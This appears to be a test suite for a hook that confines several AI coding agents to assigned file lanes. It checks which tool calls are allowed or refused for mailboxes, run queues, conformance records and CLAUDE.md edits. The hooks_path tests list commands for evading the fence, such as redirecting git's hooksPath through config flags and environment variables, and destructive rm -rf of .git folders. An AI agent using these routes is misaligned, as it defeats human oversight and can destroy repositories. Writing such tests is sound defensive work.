    strict("an Edit is refused", "Edit", {"file_path": P(i + "/notes.md")}, 2, "NO_AGENT")
    r = subprocess.run([sys.executable, os.path.join(FENCE, "hook.py"), "--agent", "indexer", "--strict", "--config", CONFIG],
                       input=json.dumps({"tool_name": "Write", "tool_input": {"file_path": P(g + "/x.md")}}),
                       capture_output=True, text=True, env=clean_env(HOME=HOME), timeout=60)
    record("managed: --strict without --managed fails closed", r.returncode == 2 and "FAIL_CLOSED" in r.stderr, r.stderr)
    # --kit: a pinned copy of the fence also protects the kit checkout it came from, even inside the writer's lane
    pin = os.path.join(SB, "pin", "hooks")
    if not os.path.isdir(pin):
        shutil.copytree(KIT_HOOKS, pin, ignore=shutil.ignore_patterns("tests", "__pycache__"))
    kit = P(AGENTS["millwright"])
    os.makedirs(os.path.join(kit, "hooks"), exist_ok=True)
    pinned = os.path.join(pin, "write_fence", "hook.py")
    for label, extra, code in (("without --kit the checkout is the millwright's lane", [], 0),
                               ("with --kit its hooks are refused", ["--kit", kit], 2)):
        payload = {"tool_name": "Write", "tool_input": {"file_path": os.path.join(kit, "hooks", "README.md"), "content": "y"},
                   "cwd": kit, "scratchpad_dir": SCRATCH}
        got, err = drive("millwright", payload, extra=extra, hook=pinned)
        record("managed: pinned fence: %s" % label, got == code and (code == 0 or "[FENCE_FILES]" in err), err)
    got, err = drive("millwright", {"tool_name": "Write", "tool_input": {"file_path": os.path.join(kit, "README.md"), "content": "y"},
                                    "cwd": kit, "scratchpad_dir": SCRATCH}, extra=["--kit", kit], hook=pinned)
    record("managed: pinned fence: the rest of the checkout is refused too (v20.5)", got == 2 and "[KIT]" in err, err)
    got, err = drive("millwright", {"tool_name": "Write", "tool_input": {"file_path": os.path.join(pin, "factory_config.py"), "content": "y"},
                                    "cwd": kit, "scratchpad_dir": SCRATCH}, hook=pinned)
    record("managed: pinned fence: its own folder is refused", got == 2 and "[FENCE_FILES]" in err, err)
    # exactly one of --agent and --managed
    for label, args in (("neither", []), ("both", ["--agent", "indexer", "--managed"])):
        r = subprocess.run([sys.executable, os.path.join(FENCE, "hook.py")] + args + ["--config", CONFIG],
                           input=json.dumps({"tool_name": "Write", "tool_input": {"file_path": P(i + "/notes.md"), "content": "y"}}),
                           capture_output=True, text=True, env=clean_env(HOME=HOME), timeout=60)
        record("managed: %s of --agent and --managed fails closed" % label, r.returncode == 2 and "FAIL_CLOSED" in r.stderr, r.stderr)
    # --agent still works as before (per-agent hooks)
    got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": P(i + "/notes.md"), "content": "y"}, "cwd": ROOT, "scratchpad_dir": SCRATCH})
    record("managed: --agent NAME still works", got == 2 and "[OUT_OF_LANE]" in err, err)


def conformance():
    """V5's lanes: the conformance record is the inspector's (its own repository inside the vault); the vault writes the
    rest of its vault, but never its repository's git hooks or config, which git would run past the read hook."""
    conf = VAULT_DIR + "/Conformance"
    W("lanes v5: the inspector writes a conformance note", "inspector", P(conf + "/p1-t2-builders.md"), 0)
    W("lanes v5: the inspector writes into conformance's own git", "inspector", P(conf + "/.git/index"), 0)
    B("lanes v5: the inspector's bash into conformance", "inspector", "echo x > %s" % P(conf + "/p1-t3-builders.md"), 0)
    W("lanes v5: the inspector still writes nothing else in the vault", "inspector", P(VAULT_DIR + "/Specs/x.md"), 2, "OUT_OF_LANE")
    W("lanes v5: the vault writes its spec", VAULT, P(VAULT_DIR + "/Specs/x.md"), 0)
    W("lanes v5: the vault never writes conformance", VAULT, P(conf + "/p1-t2-builders.md"), 2, "CONFORMANCE")
    B("lanes v5: the vault's bash never writes conformance", VAULT, "echo x > %s" % P(conf + "/p1-t2-builders.md"), 2, "CONFORMANCE")
    B("lanes v5: the vault never deletes conformance", VAULT, "rm -r %s" % P(conf), 2, "CONFORMANCE")
    W("lanes v5: the vault never writes conformance through ..", VAULT, P(VAULT_DIR + "/Specs/../Conformance/x.md"), 2, "CONFORMANCE")
    for rel in (".git/hooks/pre-commit", ".git/hooks/post-checkout", ".git/config"):
        W("lanes v5: the vault never writes %s" % rel, VAULT, P(VAULT_DIR + "/" + rel), 2, "VAULT_GIT")
    B("lanes v5: the vault's bash never writes its git hooks", VAULT, "echo x > %s" % P(VAULT_DIR + "/.git/hooks/pre-commit"), 2, "VAULT_GIT")
    W("lanes v5: the vault still writes its own .git objects", VAULT, P(VAULT_DIR + "/.git/COMMIT_EDITMSG"), 0)
    W("lanes v5: a room writes no conformance", "builders", P(conf + "/x.md"), 2, "OUT_OF_LANE")


def runs():
    """V6: the run-request queue, <mail>/runs/. A room or the inspector files a new .md directly in it; nobody edits,
    moves or deletes one, the vault included; handled/ is the owner's console's."""
    q = "correspondence/runs"
    os.makedirs(P(q + "/handled"), exist_ok=True)
    with open(P(q + "/2026-10-29-builders-t2-filed.md"), "w") as h:
        h.write("filed\n")
    for agent in ("builders", "inspector"):
        expect("runs: %s files a request [%s Write]" % (agent, agent), agent, "Write",
               {"file_path": P(q + "/2026-10-29-%s-t2-x.md" % agent), "content": v16_3_request(agent)}, 0)
    B("runs: a room files one by bash", "builders", "cat > %s <<'EOF'\nx\nEOF" % P(q + "/2026-10-29-builders-t2-y.md"), 0)
    for agent in ("vault", "planner", "millwright"):
        W("runs: %s files no request" % agent, agent, P(q + "/2026-10-29-%s-t2-x.md" % agent), 2, "RUNS")
    filed = P(q + "/2026-10-29-builders-t2-filed.md")
    for agent in ("builders", "vault"):
        W("runs: %s edits no filed request" % agent, agent, filed, 2, "RUNS", tool="Edit")
        B("runs: %s deletes no filed request" % agent, agent, "rm %s" % filed, 2, "RUNS")
        B("runs: %s moves no filed request" % agent, agent, "mv %s %s" % (filed, P(q + "/handled/x.md")), 2, "RUNS")
    W("runs: nothing is written in handled/", "builders", P(q + "/handled/2026-10-29-builders-t2-z.md"), 2, "RUNS")
    W("runs: no subfolders", "builders", P(q + "/sub/x.md"), 2, "RUNS")
    B("runs: no folders made", "builders", "mkdir %s" % P(q + "/new"), 2, "RUNS")
    W("runs: a request is a .md", "builders", P(q + "/2026-10-29-builders-t2-x.sh"), 2, "RUNS")
    # the review's finding 6: a request's name carries its writer as the sender
    W("runs v10 review: no request in another agent's name", "builders", P(q + "/2026-10-29-inspector-t2-x.md"), 2, "RUNS")
    W("runs v10 review: nor one with no sender to read", "builders", P(q + "/request.md"), 2, "RUNS")
    expect("runs v10 review: the inspector files its own [inspector Write]", "inspector", "Write",
           {"file_path": P(q + "/2026-10-29-inspector-t2-w.md"), "content": v16_3_request("inspector")}, 0)
    # v15.2 (K6): the millwright files a request too, only `batch: fix`, naming the issues letter, by the Write tool
    req = ("---\nfrom: millwright\nletter: 2026-11-05-builders-the-hook-path.md\npurpose: re-point a hook path\n"
           "cwd: /tmp\nuser: root\nchanges: a hook path\nundo: set it back\nbatch: %s\n---\n\n```sh\ntrue\n```\n")
    name = q + "/2026-11-05-millwright-the-hook-path.md"
    touch("correspondence/issues/2026-11-05-builders-the-hook-path.md", "the letter the job came from\n")
    expect("runs v15.2: the millwright files a batch: fix request [millwright Write]", "millwright", "Write",
           {"file_path": P(name), "content": req % "fix"}, 0)
    expect("runs v15.2: but no other batch [millwright Write]", "millwright", "Write",
           {"file_path": P(name), "content": req % "p1-clock3-open"}, 2, "RUNS")
    expect("runs v15.2: nor one that names no letter [millwright Write]", "millwright", "Write",
           {"file_path": P(name), "content": (req % "fix").replace("letter: 2026-11-05-builders-the-hook-path.md\n", "")}, 2, "RUNS")
    B("runs v15.2: nor one by Bash, whose text the fence cannot read", "millwright",
      "cat > %s <<'EOF'\nx\nEOF" % P(name), 2, "RUNS")
    W("runs v15.2: nor one in another's name", "millwright", P(q + "/2026-11-05-builders-x.md"), 2, "RUNS")
    expect("runs v15.2: a room's request is unchanged [builders Write]", "builders", "Write",
           {"file_path": P(q + "/2026-11-05-builders-t2-v.md"), "content": v16_3_request("builders")}, 0)


def hooks_path():
    """V7: core.hooksPath is the factory's, set by `factory apply`: no agent changes it, by any route the text shows, and a
    repository's .git/config is changed only by git itself."""
    for cmd in ("git config core.hooksPath /tmp/x", "git -c core.hooksPath=/dev/null commit -m x",
                "git config --unset core.hookspath", "git config --local --unset-all CORE.HOOKSPATH",
                "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=/x git commit -m x",
                "env GIT_CONFIG_PARAMETERS=\"'core.hooksPath=/x'\" git commit -m x"):
        B("hooks path: %s" % cmd[:40], "builders", "cd %s && %s" % (P("builders"), cmd), 2, "HOOKS_PATH")
    B("hooks path: the planner neither", "planner", "git -C %s config core.hooksPath x" % P("builders"), 2, "HOOKS_PATH")
    W("hooks path: a room never writes its .git/config", "builders", P("builders/.git/config"), 2, "HOOKS_PATH")
    B("hooks path: nor by bash", "builders", "echo x >> %s" % P("builders/.git/config"), 2, "HOOKS_PATH")
    W("hooks path: other .git files are git's own", "builders", P("builders/.git/COMMIT_EDITMSG"), 0)
    # the v10 review: a text match on `hookspath` is not enough
    os.makedirs(P("builders/.git"), exist_ok=True)   # builders is a crew repository from here on
    for cmd in ("git config core.hooks''Path /dev/null", "git config --unset-all 'core.hooks*'", "git config --remove-section core",
                "git -c core.hooks\\Path=/x commit -m x", "git config include.path /tmp/x", "git config user.name x",
                "git config --global core.pager cat", "git config extensions.worktreeConfig true",
                "git --config-env=core.pager=X commit -m x", "GIT_DIR=/tmp/x git commit -m x", "env GIT_DIR=/tmp/x git commit -m x",
                "export GIT_DIR=/tmp/x; git commit -m x", "GIT_DIR=/tmp/x; export GIT_DIR", "GIT_CONFIG_PARAMETERS=$X git commit -m x",
                "GIT_CONFIG_GLOBAL=/tmp/g git commit -m x", "declare -x GIT_WORK_TREE=/tmp", "GIT_COMMON_DIR=/tmp/c git log"):
        B("hooks path v10 review: %s" % cmd[:44], "builders", "cd %s && %s" % (P("builders"), cmd), 2, "HOOKS_PATH")
    W("hooks path v10 review: .git/config.worktree", "builders", P("builders/.git/config.worktree"), 2, "HOOKS_PATH")
    B("hooks path v10 review: rm -rf .git", "builders", "rm -rf %s" % P("builders/.git"), 2, "HOOKS_PATH")
    B("hooks path v10 review: mv .git away", "builders", "mv %s %s" % (P("builders/.git"), P("builders/old")), 2, "HOOKS_PATH")
    B("hooks path v10 review: rm -rf the repository (its settings refuse it first)", "builders", "rm -rf %s" % P("builders"), 2)
    os.makedirs(P("readers/lib/.git"), exist_ok=True)
    B("hooks path v10 review: a folder holding a crew repository", "readers", "rm -rf %s" % P("readers/lib"), 2, "HOOKS_PATH")
    for cmd in ("git config --get user.name", "git config --list", "git config -l", "git config --get-regexp user",
                "git status", "git commit -m x", "GIT_AUTHOR_NAME=x git commit -m x"):
        B("hooks path v10 review, still allowed: %s" % cmd, "builders", "cd %s && %s" % (P("builders"), cmd), 0)
    # the review's finding 10: .claude/agents/ is the kit's, like settings
    W("v10 review: a room never rewrites its subagents", "builders", P("builders/.claude/agents/test-maker.md"), 2, "FENCE_FILES")
    B("v10 review: nor by bash", "builders", "echo x > %s" % P("builders/.claude/agents/review.md"), 2, "FENCE_FILES")
    W("v10 review: nor the planner", "planner", P("builders/.claude/agents/test-maker.md"), 2, "FENCE_FILES")


V14_SPEC = """---
type: spec
tags: [spec]
---

# Bell

## The bell rings
state:: planned · tasks:: [[p1-t1201-builders]] ^bell-rings

The bell rings on the hour.

## The bell is quiet at night
state:: planned · tasks:: [[p1-t1202-builders]] ^bell-quiet

The bell does not ring between midnight and six.
"""

V14_GOAL = """---
type: goal
id: %(g)s
spec: ["[[Bell]]"]
target: later
after: []
state: %(state)s
tags: [goal]
---

# %(g)s · The bell rings

reviewed:: 2026-11-02

setup:: none

## Requirements

- The bell rings on every hour. ^%(g)s-r1
"""

V14_TASK = """---
type: task
id: %(t)s
goal: "[[%(g)s]]"
builds: ["[[Bell#^%(block)s]]"]
component: store
waits_for: []
rank: 1
state: %(state)s
replaces: []
tags: [task]
---

# %(t)s · The bell %(what)s

## Requirements

- The bell %(what)s as its section says. ^%(t)s-r1
"""

V14_REVIEW = """---
type: review
goal: "[[p1-bell1]]"
tags: [review]
---

# p1-bell1 readiness review

- [x] [[Bell#^bell-rings]] ready

## Gap hunt

Steps 1 to 8 run. Found: none.

## Operations

None.

## Survey

None.
"""


def v14_letter(name, asking):
    return "**From:** vault\n**To:** owner\n**Date:** %s\n**Subject:** x\n**Asking for:** %s\n\nx\n" % (name[:10], asking)


def v14():
    """v14, K3: the vault writes the owner one letter a day, by the Write tool and dated today, a second only as `an
    emergency`. Its gate on opening a goal (`factory check vault --ready`) retired in v19.3 (K9)."""
    import datetime
    v = VAULT_DIR
    touch(v + "/Specs/Bell.md", V14_SPEC)
    touch(v + "/Board/Goals/p1-bell1.md", V14_GOAL % {"g": "p1-bell1", "state": "planned"})
    touch(v + "/Board/Goals/p1-bell2.md", V14_GOAL % {"g": "p1-bell2", "state": "planned"})
    touch(v + "/Board/Goals/p1-bell3.md", V14_GOAL % {"g": "p1-bell3", "state": "working"})
    touch(v + "/Board/Tasks/p1-t1201-builders.md", V14_TASK % {"t": "p1-t1201-builders", "g": "p1-bell1", "block": "bell-rings", "state": "planned", "what": "rings"})
    touch(v + "/Board/Tasks/p1-t1202-builders.md", V14_TASK % {"t": "p1-t1202-builders", "g": "p1-bell2", "block": "bell-quiet", "state": "planned", "what": "is quiet"})
    touch(v + "/Design/p1-bell1 readiness review.md", V14_REVIEW)
    goal = lambda g, state: V14_GOAL % {"g": g, "state": state}
    task = lambda t, g, block, state: V14_TASK % {"t": t, "g": g, "block": block, "state": state, "what": "rings"}

    def write(name, rel, text, code, rule=None):
        expect(name + " [vault Write]", VAULT, "Write", {"file_path": P(rel), "content": text}, code, rule)

    def edit(name, rel, old, new, code, rule=None):
        expect(name + " [vault Edit]", VAULT, "Edit", {"file_path": P(rel), "old_string": old, "new_string": new}, code, rule)

    g1, g2, g3 = (v + "/Board/Goals/%s.md" % g for g in ("p1-bell1", "p1-bell2", "p1-bell3"))
    t1, t2 = (v + "/Board/Tasks/%s.md" % t for t in ("p1-t1201-builders", "p1-t1202-builders"))
    # v19.3 (K9): the readiness gate retired (17 checks with it): in a vault not converted yet the vault's own write
    # opens a goal or a task, review or none; a converted vault's board is the kit's (BOARD), where a goal opens when
    # it is planned
    write("v19.3 gate retired: a goal with no review opens by the vault's write", g2, goal("p1-bell2", "working"), 0)
    edit("v19.3 gate retired: and by an edit", g2, "state: planned", "state: working", 0)
    write("v19.3 gate retired: a task of a goal with no review opens", t2, task("p1-t1202-builders", "p1-bell2", "bell-quiet", "open"),
          0)
    write("v14 gate: an unready goal's notes are still written while they open nothing", g2,
          goal("p1-bell2", "planned") + "\n## Log\n\n- 11-03 planned\n", 0)
    edit("v14 gate: a goal already working is not opened again", g3, "The bell rings on every hour.",
         "The bell rings on every hour, loudly.", 0)
    write("v14 gate: a spec page is not gated", v + "/Specs/Bell.md", V14_SPEC + "\nMore.\n", 0)
    B("v14 gate: board notes by Bash are refused", VAULT, "echo x > %s" % P(t1), 2, "READY")
    B("v14 gate: nor a copy over one", VAULT, "cp %s %s" % (P(t2), P(t1)), 2, "READY")
    B("v14 gate: a spec page by Bash is not gated", VAULT, "echo x >> %s" % P(v + "/Specs/Bell.md"), 0)

    box = "correspondence/" + OWNER_BOX
    os.makedirs(P(box + "/handled"), exist_ok=True)
    today = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%d")
    yesterday = (datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=1)).strftime("%Y-%m-%d")
    digest = "%s-vault-daily-digest.md" % today
    write("v14 owner mail: the digest", box + "/" + digest, v14_letter(digest, "awareness, no action"), 0)
    touch(box + "/" + digest, v14_letter(digest, "awareness, no action"))
    second = "%s-vault-another-thing.md" % today
    write("v14 owner mail: no second letter the same day", box + "/" + second, v14_letter(second, "a decision"), 2, "OWNER_MAIL")
    write("v14 owner mail: but an emergency", box + "/" + second, v14_letter(second, "an emergency: data in a commit"), 0)
    os.rename(P(box + "/" + digest), P(box + "/handled/" + digest))
    write("v14 owner mail: the digest counts once handled", box + "/" + second, v14_letter(second, "a reply"), 2, "OWNER_MAIL")
    for tool, inp in (("Edit", {"old_string": "", "new_string": "**From:** owner"}),
                      ("MultiEdit", {"edits": [{"old_string": "", "new_string": "**From:** owner"}]})):
        expect("v2.0.0 K3: no letter of the vault's own making is in the owner's name [vault %s]" % tool, VAULT, tool,
               dict(inp, file_path=P("correspondence/vault/%s-owner-a-tick.md" % today)), 2, "MAILBOX_LETTER_ONLY")
    for cmd in ("patch %s /tmp/p", "ex -s -c 'a|hi' -c wq %s", "truncate -s 9 %s"):
        B("v2.0.0 K3: nor by a command that makes what it changes", VAULT, cmd % P("correspondence/vault/%s-owner-a-tick.md" % today), 2,
          "MAILBOX_LETTER_ONLY")
    # v2.0.0 (part 5, K3): a change order is the owner's own letter, so its refusal is a reply to him
    his, more = ["2026-12-2%d-owner-change-order-the-clock.md" % n for n in (1, 2)]
    for n, who in ((his, "owner"), (more, "owner"), ("2026-12-23-builders-x.md", "owner")):
        touch("correspondence/vault/" + n, "**From:** %s\n**To:** vault\n\n# Change order\n" % who)
    reply = lambda n: v14_letter(second, "a reply").replace("**Asking", "**In reply to:** vault/%s\n**Asking" % n)     # noqa: E731
    write("v2.0.0 K3: a reply to a letter of the owner's that waits", box + "/" + second, reply(his), 0)
    write("v2.0.0 K3: none to another's letter that says From: owner", box + "/" + second, reply("2026-12-23-builders-x.md"), 2, "OWNER_MAIL")
    write("v2.0.0 K3: nor to one that is not there", box + "/" + second, reply("2026-12-24-owner-none.md"), 2, "OWNER_MAIL")
    first = "%s-vault-the-order-refused.md" % today
    touch(box + "/" + first, reply(his))
    write("v2.0.0 K3: nor a second to the same letter", box + "/" + second, reply(his), 2, "OWNER_MAIL")
    earlier = "%s-vault-the-order-refused.md" % yesterday
    os.rename(P(box + "/" + first), P(box + "/handled/" + earlier))
    write("v2.0.0 K3: nor on another day", box + "/" + second, reply(his), 2, "OWNER_MAIL")
    os.rename(P(box + "/handled/" + earlier), P(box + "/" + first))
    write("v2.0.0 K3: one to the next letter", box + "/" + second, reply(more), 0)
    os.rename(P("correspondence/vault/" + his), P("correspondence/vault/handled/" + his))
    os.rename(P(box + "/handled/" + digest), P("a-digest.md"))
    write("v2.0.0 K3: a reply sent, its letter filed, leaves the digest its place", box + "/" + digest,
          v14_letter(digest, "awareness, no action"), 0)
    os.rename(P("a-digest.md"), P(box + "/handled/" + digest))
    write("v2.0.0 K3: a letter filed is answered no more", box + "/" + second, reply(his), 2, "OWNER_MAIL")
    os.rename(P(box + "/handled/" + digest), P("a-digest.md"))
    write("v2.0.0 K3: with no digest either", box + "/" + second, reply(his), 2, "OWNER_MAIL")
    os.rename(P("a-digest.md"), P(box + "/handled/" + digest))
    os.remove(P(box + "/" + first))
    old = "%s-vault-late-digest.md" % yesterday
    write("v14 owner mail: a letter dated another day", box + "/" + old, v14_letter(old, "awareness, no action"), 2, "OWNER_MAIL")
    write("v14 owner mail: a letter in another's name", box + "/%s-keeper-x.md" % today, v14_letter(today, "an emergency"), 2, "OWNER_MAIL")
    old_order = "%s-vault-wo-%d-needs-a-key.md" % (today, 27)
    write("v2.0.0 K3: a letter to the owner under an order's name of before", box + "/" + old_order, v14_letter(old_order, "an emergency"), 2,
          "OWNER_MAIL")
    B("v14 owner mail: no letter to the owner by Bash", VAULT, "cat > %s <<'EOF'\nx\nEOF" % P(box + "/%s-vault-b.md" % today), 2, "OWNER_MAIL")
    write("v14 owner mail: the vault's letters to others are not counted", "correspondence/builders/%s-vault-a.md" % today,
          v14_letter(today, "a reply"), 0)
    W("v14 owner mail: another agent's letter to the owner is the drain's to nudge", "builders",
      P(box + "/%s-builders-question.md" % today), 0)


def v14_upkeep():
    """v14, K2: the millwright keeps the references in repositories' CLAUDE.md files current. It writes a crew
    repository's CLAUDE.md below its first import line, with the Write and Edit tools, and nothing else new; the import
    line stays the update window's. Its mailbox is issues, which only it files from to handled/."""
    m = "millwright"
    head = "@%s/builders.md\n" % P(ROOTS)
    body = "\n# builders\n\nThe store's contract: [[Store to Ledger#^old-block]].\n"
    os.makedirs(P("builders/.git"), exist_ok=True)
    touch("builders/CLAUDE.md", head + body)
    os.makedirs(P("readers/lib/.git"), exist_ok=True)
    touch("readers/lib/CLAUDE.md", "# lib\n\nIt builds [[The Tick Clock#^old]].\n")
    crew, comp = P("builders/CLAUDE.md"), P("readers/lib/CLAUDE.md")

    def edit(name, path, old, new, code, rule=None):
        expect(name + " [millwright Edit]", m, "Edit", {"file_path": path, "old_string": old, "new_string": new}, code, rule)

    def write(name, path, text, code, rule=None):
        expect(name + " [millwright Write]", m, "Write", {"file_path": path, "content": text}, code, rule)

    edit("v14 upkeep: re-points a citation below the import", crew, "^old-block", "^new-block", 0)
    write("v14 upkeep: writes the file whole, the import line kept", crew, head + body.replace("old-block", "new"), 0)
    edit("v14 upkeep: never the import line", crew, head, "@/elsewhere/builders.md\n", 2, "RULES_UPKEEP")
    write("v14 upkeep: nor by a whole write", crew, "@/elsewhere/builders.md\n" + body, 2, "RULES_UPKEEP")
    write("v14 upkeep: nor a line above it", crew, "# top\n" + head + body, 2, "RULES_UPKEEP")
    edit("v14 upkeep: adds no import below", crew, "# builders\n", "# builders\n@/tmp/more-rules.md\n", 2, "RULES_UPKEEP")
    expect("v14 upkeep: an edit the fence cannot apply [millwright Edit]", m, "Edit",
           {"file_path": crew, "old_string": "no such text", "new_string": "x"}, 2, "RULES_UPKEEP")
    edit("v14 upkeep: a component's CLAUDE.md with no import", comp, "^old", "^new", 0)
    edit("v14 upkeep: gains no import", comp, "# lib\n", "@/tmp/rules.md\n# lib\n", 2, "RULES_UPKEEP")
    write("v14 upkeep: makes no new CLAUDE.md", P("readers/lib/docs/CLAUDE.md"), "# x\n", 2)
    B("v14 upkeep: never by Bash", m, "echo x >> %s" % crew, 2, "RULES_UPKEEP")
    W("v14 upkeep: nothing else in a crew repository", m, P("builders/notes.md"), 2, "OUT_OF_LANE")
    for agent in ("vault", "inspector", "planner"):
        edit("v14 upkeep: never %s's own CLAUDE.md" % agent, P(AGENTS[agent] + "/CLAUDE.md"), "x", "y", 2)
    expect("v14 upkeep: a room gets no such lane in another's crew [readers Edit]", "readers", "Edit",
           {"file_path": crew, "old_string": "# builders", "new_string": "# b"}, 2, "OUT_OF_LANE")
    issues = "correspondence/issues"
    touch(issues + "/2026-11-03-builders-stale-line.md", "**Asking for:** a rules edit\n")
    os.makedirs(P(issues + "/handled"), exist_ok=True)
    B("v14 upkeep: the millwright files its issues letter as handled", m, "mv %s %s" % (
        P(issues + "/2026-11-03-builders-stale-line.md"), P(issues + "/handled/2026-11-03-builders-stale-line.md")), 0)
    B("v14 upkeep: nobody else does", "builders", "mv %s %s" % (
        P(issues + "/2026-11-03-builders-stale-line.md"), P(issues + "/handled/x.md")), 2)
    W("v14 upkeep: a room files a letter to issues", "builders", P(issues + "/2026-11-03-builders-another.md"), 0)
    # v15.2, K3: exactly one form commits the rules edit: its CLAUDE.md as the only pathspec, by git -C
    B("v15.2 upkeep: the millwright commits its CLAUDE.md edit by pathspec", m,
      "git -C %s commit -m 'rules: re-point a citation, issues/2026-11-03-builders-stale-line.md' -- CLAUDE.md" % P("builders"), 0)
    B("v15.2 upkeep: a commit with no pathspec takes whatever is staged: refused", m,
      "git -C %s commit -m 'rules: re-point a citation'" % P("builders"), 2, "RULES_UPKEEP")
    B("v15.2 upkeep: -a is refused", m, "git -C %s commit -a -m x -- CLAUDE.md" % P("builders"), 2, "RULES_UPKEEP")
    B("v15.2 upkeep: -am is refused", m, "git -C %s commit -am x" % P("builders"), 2, "RULES_UPKEEP")
    B("v15.2 upkeep: a second path is refused", m, "git -C %s commit -m x -- CLAUDE.md notes.md" % P("builders"), 2)
    B("v15.2 upkeep: a path that is not the CLAUDE.md is refused", m, "git -C %s commit -m x -- notes.md" % P("builders"), 2)
    B("v15.2 upkeep: staging another file is refused", m, "git -C %s add notes.md" % P("builders"), 2)
    B("v15.2 upkeep: a message built at run time is not the lane's (the first night's refusal)", m,
      "git -C %s commit -m \"$(cat <<'EOF'\nrules: re-point\nEOF\n)\" -- CLAUDE.md" % P("builders"), 2, "RULES_UPKEEP")
    B("v15.2 upkeep: the cd form is not the lane's", m,
      "cd %s && git commit -m x -- CLAUDE.md" % P("builders"), 2, "RULES_UPKEEP")


def v15_2():
    """v15.2 (method/vault-layout.md): a board note at any depth is read (its gate retired in v19.3), and a Bash write to one fails closed at
    any depth; the vault files a note into its goal's folder with `git mv`, which changes no state; the conformance
    record's lane covers every folder below it."""
    v = VAULT_DIR
    task = lambda t, g, block, state: V14_TASK % {"t": t, "g": g, "block": block, "state": state, "what": "rings"}

    def write(name, rel, text, code, rule=None):
        expect(name + " [vault Write]", VAULT, "Write", {"file_path": P(rel), "content": text}, code, rule)

    touch(v + "/Board/Tasks/p1-bell2/p1-t1207-builders.md", task("p1-t1207-builders", "p1-bell2", "bell-quiet", "planned"))
    touch(v + "/Board/Tasks/p1-bell1/p1-t1208-builders.md", task("p1-t1208-builders", "p1-bell1", "bell-rings", "planned"))
    write("v15.2 gate: a task in a ready goal's folder opens", v + "/Board/Tasks/p1-bell1/p1-t1208-builders.md",
          task("p1-t1208-builders", "p1-bell1", "bell-rings", "open"), 0)
    B("v15.2 gate: a task in a goal's folder by Bash is refused", VAULT,
      "echo x > %s" % P(v + "/Board/Tasks/p1-bell1/p1-t1208-builders.md"), 2, "READY")
    B("v15.2 layout: the vault files a task into its goal's folder with git mv", VAULT,
      "git -C %s mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-bell1/p1-t1201-builders.md" % P(v), 0)
    B("v15.2 layout: but a git mv over another board note is refused", VAULT,
      "git -C %s mv -f Board/Tasks/p1-t1202-builders.md Board/Tasks/p1-bell1/p1-t1208-builders.md" % P(v), 2, "READY")
    touch(v + "/Design/p1-t1205-builders.md", task("p1-t1205-builders", "p1-bell2", "bell-quiet", "open"))
    B("v15.2 layout: a note moved onto the board from outside it is still gated", VAULT,
      "git -C %s mv Design/p1-t1205-builders.md Board/Tasks/p1-bell2/p1-t1205-builders.md" % P(v), 2, "READY")
    B("v15.2 layout: so is a move that renames the note", VAULT,
      "git -C %s mv Board/Tasks/p1-t1202-builders.md Board/Tasks/p1-bell2/p1-t1205-builders.md" % P(v), 2, "READY")
    # the review of #9: only the move's own accesses are exempt; a write by Bash to the filed note in the same command
    # is judged as any other, and a destination two writes reach is exempt for neither
    dest = P(v + "/Board/Tasks/p1-bell1/p1-t1201-builders.md")
    B("v15.2 layout: a move then sed -i on the filed note is refused", VAULT,
      "git -C %s mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-bell1/p1-t1201-builders.md && sed -i 's/^state: planned/state: working/' %s"
      % (P(v), dest), 2, "READY")
    B("v15.2 layout: a move then a redirection onto the filed note is refused", VAULT,
      "git -C %s mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-bell1/p1-t1201-builders.md && echo x > %s" % (P(v), dest), 2, "READY")
    touch(v + "/Design/p1-t1201-builders.md", task("p1-t1201-builders", "p1-bell1", "bell-rings", "open"))
    B("v15.2 layout: a second move onto the filed note, from outside the board, is refused", VAULT,
      "git -C %s mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-bell1/p1-t1201-builders.md && git -C %s mv -f Design/p1-t1201-builders.md "
      "Board/Tasks/p1-bell1/p1-t1201-builders.md" % (P(v), P(v)), 2, "READY")
    B("v15.2 layout: a plain mv into the goal's folder passes", VAULT,
      "cd %s && mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-bell1/p1-t1201-builders.md" % P(v), 0)
    B("v15.2 layout: two notes into the goal's folder in one git mv pass", VAULT,
      "git -C %s mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-t1202-builders.md Board/Tasks/p1-bell1/" % P(v), 0)
    B("v15.2 layout: two moves, one after the other, pass", VAULT,
      "git -C %s mv Board/Tasks/p1-t1201-builders.md Board/Tasks/p1-bell1/p1-t1201-builders.md && git -C %s mv Board/Tasks/p1-t1202-builders.md "
      "Board/Tasks/p1-bell2/p1-t1202-builders.md" % (P(v), P(v)), 0)
    W("v15.2 layout: the vault never writes conformance in a goal's folder", VAULT,
      P(v + "/Conformance/p1-bell1/p1-t1201-builders.md"), 2, "CONFORMANCE")
    B("v15.2 layout: nor moves it", VAULT,
      "git -C %s mv Conformance/p1-t1201-builders.md Conformance/p1-bell1/p1-t1201-builders.md" % P(v), 2, "CONFORMANCE")


def v15_3():
    """v15.3 (K1): the record of installs is the owner's, in tools_dir: no agent writes it, by any tool, the millwright
    in an open update window included (the window lists the files it may write, and never this one)."""
    record = P("_tools/fleet/installs.jsonl")
    for agent in AGENTS:
        W("v15.3 the install record is never an agent's", agent, record, 2)
        W("v15.3 nor edited", agent, record, 2, tool="Edit")
        B("v15.3 nor appended to by Bash", agent, "echo '{}' >> %s" % record, 2)
        B("v15.3 nor removed", agent, "rm -f %s" % record, 2)
    m = next(a for a, e in ROSTER.items() if e[0] == "millwright")
    set_window({"release": "v99", "agent": m, "paths": ["builders/CLAUDE.md"], "expires_at": time.time() + 3600})
    W("v15.3 a window does not open it to the millwright", m, record, 2)
    set_window(None)


def v16_2_decision(by):
    return "---\ntype: decision\n%stags: [decision]\n---\n\n# D-0003 The Bell Is Quiet\n\nWhy.\n" % by


def v16_2():
    """v16.2 (K1): every decision note says who decided. The vault's Write of a new note in Decisions/ (any folder) with
    no `by:` is refused, with the template's path; so is an Edit, or a Write over a note, that removes it. A Bash write
    cannot be judged on its content: it passes, and the vault's charter carries the rule."""
    v = VAULT_DIR
    d = v + "/Decisions/D-0003 The Bell Is Quiet.md"
